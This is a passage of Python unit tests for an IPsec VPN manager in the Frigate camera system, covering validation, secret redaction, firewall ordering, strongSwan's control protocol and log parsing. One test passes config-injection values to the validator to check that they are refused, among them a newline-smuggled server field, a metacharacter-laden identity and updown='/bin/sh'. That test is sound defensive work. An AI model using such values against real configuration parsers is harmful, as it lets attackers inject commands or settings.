        from frigate.api.vpn import _details

        with self.assertRaises(ValidationError) as cm:
            make_ipsec(**changes)
        return _details(cm.exception).get("code")

    def test_asks_for_what_each_way_to_sign_in_needs(self):
        user = {"username": "cam", "password": "pw", "sign_in": "user"}
        self.assertEqual(self.code_of(shared_key=None), "ipsec_key_required")
        self.assertEqual(self.code_of(sign_in="user"), "ipsec_user_required")
        self.assertEqual(
            self.code_of(**user, version="ikev1", shared_key=None),
            "ipsec_key_required",
        )
        # the certificate of the server takes the place of the key
        make_ipsec(**user, shared_key=None)

    def test_refuses_what_could_do_harm(self):
        self.assertEqual(self.code_of(server="a b"), "endpoint_host")
        self.assertEqual(self.code_of(server="x\nload = y"), "endpoint_host")
        self.assertEqual(self.code_of(shared_key="a\nb"), "ipsec_secret_format")
        self.assertEqual(self.code_of(local_id="a;b{}"), "ipsec_id_format")
        self.assertEqual(self.code_of(allowed_ips=["0.0.0.0/0"]), "full_tunnel")
        self.assertEqual(self.code_of(address="nope"), "invalid_address")
        self.assertEqual(self.code_of(ca_certificate="hello"), "ipsec_certificate")
        self.assertEqual(self.code_of(server="192.168.70.1"), "ipsec_server_in_subnet")
        with self.assertRaises(ValidationError):
            make_ipsec(updown="/bin/sh")

    def test_secrets_are_never_told(self):
        tunnel = make_ipsec(
            sign_in="user", version="ikev1", username="cam", password="pass word"
        )
        for told in (
            tunnel.redacted(),
            tunnel.connection(),
            ipsec.daemon_config(Path("/run/a.sock"), Path("/run/a.log")),
        ):
            self.assertNotIn("secret key", str(told))
            self.assertNotIn("pass word", str(told))
        self.assertTrue(tunnel.redacted()["has_shared_key"])
        self.assertTrue(tunnel.redacted()["has_password"])

    def test_takes_an_address_from_the_server_or_its_own(self):
        given = make_ipsec().connection()["ip1"]
        self.assertEqual(given["vips"], ["0.0.0.0"])
        self.assertNotIn("local_ts", given["children"]["ip1"])
        address = "10.5.0.9/24"
        own = make_ipsec(address=address).connection()["ip1"]
        self.assertNotIn("vips", own)
        self.assertEqual(own["children"]["ip1"]["local_ts"], ["10.5.0.9"])
        # that has to be exactly what the other side expects
        old = make_ipsec(address=address, version="ikev1").connection()["ip1"]
        self.assertEqual(old["children"]["ip1"]["local_ts"], ["10.5.0.0/24"])

    def test_ikev1_gets_each_subnet_and_each_encryption_on_its_own(self):
        nets = ["192.168.70.0/24", "192.168.71.0/24"]
        self.assertEqual(
            len(make_ipsec(allowed_ips=nets).connection()["ip1"]["children"]), 1
        )
        old = make_ipsec(allowed_ips=nets, version="ikev1", dh_group=2)
        children = old.connection()["ip1"]["children"]
        self.assertEqual(
            [c["remote_ts"] for c in children.values()], [[n] for n in nets]
        )
        ike, esp = old.proposals()
        self.assertIn("aes128-sha1-modp1024", ike)
        self.assertTrue(all(p.count("-") == 2 for p in ike + esp))
        # weak ones are only offered if somebody chooses them
        usual = make_ipsec(version="ikev1").proposals()
        self.assertNotIn("modp1024", str(usual))
        self.assertNotIn("modp1024", str(make_ipsec().proposals()))


class TestIpsecManager(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.runner = FakeRunner()

    def manager(self, problem=None, tools=("ip", "iptables", "charon-systemd")):
        self.ipsec = FakeIpsec(self.runner, problem)
        return VpnManager(
            state_dir=self.tmp,
            runner=self.runner,
            which=lambda t: f"/usr/bin/{t}" if t in tools else None,
            net_admin=lambda: True,
            exists=lambda p: True,
            ipsec=self.ipsec,
        )

    def test_never_removes_the_protection_of_another_tunnel(self):
        # without comments, rules for the same interface look the same
        self.runner.fail_on = ["--comment"]
        mgr = self.manager()
        for name, subnet in (("ip1", "192.168.70.0/24"), ("ip2", "192.168.71.0/24")):
            mgr.create(make_ipsec(name=name, allowed_ips=[subnet]))
            mgr.up(name)

        self.runner.calls.clear()
        mgr.down("ip1")  # its process had gone, and ip2 has got its interface
        removed = [c for c, _ in self.runner.calls if c[1] == "-D"]
        self.assertEqual(removed, [])
        mgr.down("ip2")
        self.assertTrue([c for c, _ in self.runner.calls if c[1] == "-D"])

    def test_firewall_stands_before_it_connects(self):
        mgr = self.manager()
        mgr.create(make_ipsec(address="10.5.0.9/24"))
        self.assertTrue(mgr.up("ip1")["connected"])
        cmds = [" ".join(c) for c, _ in self.runner.calls]
        connect = cmds.index("<ipsec connect> ip1")
        rules = [i for i, c in enumerate(cmds) if c.startswith("iptables -I")]
        self.assertEqual(len(rules), 3)
        self.assertLess(max(rules), connect)
        # it's the interface that strongSwan has made
        self.assertTrue(all("-i ipsec3 " in cmds[i] for i in rules))
        self.assertTrue(all("frigate-vpn:fv-ip1" in cmds[i] for i in rules))
        self.assertIn("ip address add 10.5.0.9 dev ipsec3", cmds)
        # without a connection, nothing for the cameras goes to the internet
        self.assertTrue(any("replace unreachable 192.168.70.0/24" in c for c in cmds))
        mgr.down("ip1")
        self.assertTrue(
            any(
                "del unreachable 192.168.70.0/24" in " ".join(c)
                for c, _ in self.runner.calls[len(cmds) :]
            )
        )

    def test_refusal_takes_everything_away_again(self):
        mgr = self.manager(problem=ipsec.summarise_log("AUTHENTICATION_FAILED"))
        mgr.create(make_ipsec())
        with self.assertRaises(VpnError) as cm:
            mgr.up("ip1")
        self.assertEqual(cm.exception.code, "ipsec_auth_failed")
        self.assertEqual(self.ipsec.running, set())
        self.assertIn(["iptables", "-D"], [c[:2] for c, _ in self.runner.calls])

    def test_says_what_is_missing(self):
        types = self.manager(tools=("ip", "iptables")).capabilities()["types"]
        self.assertEqual(types["ipsec"]["reason_details"][0]["code"], "ipsec_missing")

    def test_changes_keep_the_secrets(self):
        mgr = self.manager()
        mgr.create(make_ipsec(dh_group=2, local_id="me"))
        mgr.update("ip1", {"server": "new.example.com"}, frozenset({"dh_group"}))
        tunnel = mgr.get("ip1")
        self.assertEqual(tunnel.server, "new.example.com")
        self.assertEqual(tunnel.shared_key, "secret key")
        self.assertIsNone(tunnel.dh_group)
        self.assertEqual(tunnel.local_id, "me")
        with self.assertRaises(VpnValidationError):
            mgr.update("ip1", {"peer_public_key": "x"})


class TestVici(unittest.TestCase):
    """The protocol of strongSwan's control socket."""

    MESSAGE = {
        "a": "1",
        "section": {"list": ["x", "y = z\n}"], "inner": {"k": "v"}},
        "empty": [],
    }

    def test_messages_come_back_as_they_were(self):
        self.assertEqual(vici.decode(vici.encode(self.MESSAGE)), self.MESSAGE)

    def test_example_from_the_protocol_description(self):
        self.assertEqual(vici.encode({"key1": "value1"}), b"\x03\x04key1\x00\x06value1")

    def test_refuses_broken_messages(self):
        for raw in (b"\x03\x04ke", b"\x09", b"\x02"):
            with self.assertRaises(vici.ViciError):
                vici.decode(raw)

    def test_asks_for_connections(self):
        import socket as socketlib
        import struct

        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "v.sock"
            srv = socketlib.socket(socketlib.AF_UNIX, socketlib.SOCK_STREAM)
            srv.bind(str(path))
            srv.listen(1)
            self.addCleanup(srv.close)

            def packet(kind, body=b""):
                data = bytes([kind]) + body
                return struct.pack("!I", len(data)) + data

            def serve():
                conn, _ = srv.accept()
                with conn:
                    conn.recv(200)
                    conn.sendall(packet(5))
                    conn.recv(200)
                    event = b"\x07list-sa" + vici.encode({"ip1": {"state": "UP"}})
                    conn.sendall(packet(7, event) + packet(1))

            threading.Thread(target=serve, daemon=True).start()
            with vici.Vici(path) as client:
                self.assertEqual(
                    client.stream("list-sas", "list-sa"), [{"ip1": {"state": "UP"}}]
                )


class TestIpsecLog(unittest.TestCase):
    """Lines that strongSwan 5.9 has really written."""

    def test_says_what_went_wrong(self):
        for code, lines in {
            "ipsec_auth_failed": "11[ENC] parsed IKE_AUTH response 1 [ N(AUTH_FAILED) ]",
            "ipsec_no_proposal": "11[IKE] received NO_PROPOSAL_CHOSEN notify error",
            "ipsec_wrong_subnets": "11[IKE] received TS_UNACCEPTABLE notify, no "
            "CHILD_SA built",
            # it tells the other side with AUTH_FAILED
            "ipsec_untrusted": '11[CFG] no issuer certificate found for "CN=a"\n'
            "11[IKE] no trusted RSA public key found for 'a'\n"
            "11[ENC] generating INFORMATIONAL request 2 [ N(AUTH_FAILED) ]",
            "ipsec_unknown_host": "11[LIB] resolving 'a.invalid' failed: Name or "
            "service not known\n11[IKE] unable to resolve a.invalid, initiate aborted",
            "ipsec_no_answer": "11[IKE] giving up after 3 retransmits",
        }.items():
            summary = ipsec.summarise_log(lines)
            self.assertIsNotNone(summary, code)
            self.assertEqual(summary.code, code)

    def test_forgets_what_was_wrong_the_last_time(self):
        self.assertIsNone(
            ipsec.summarise_log(
                "11[IKE] giving up after 3 retransmits\n"
                "12[IKE] initiating IKE_SA ip1[2] to 192.0.2.1"
            )
        )


if __name__ == "__main__":
    unittest.main()
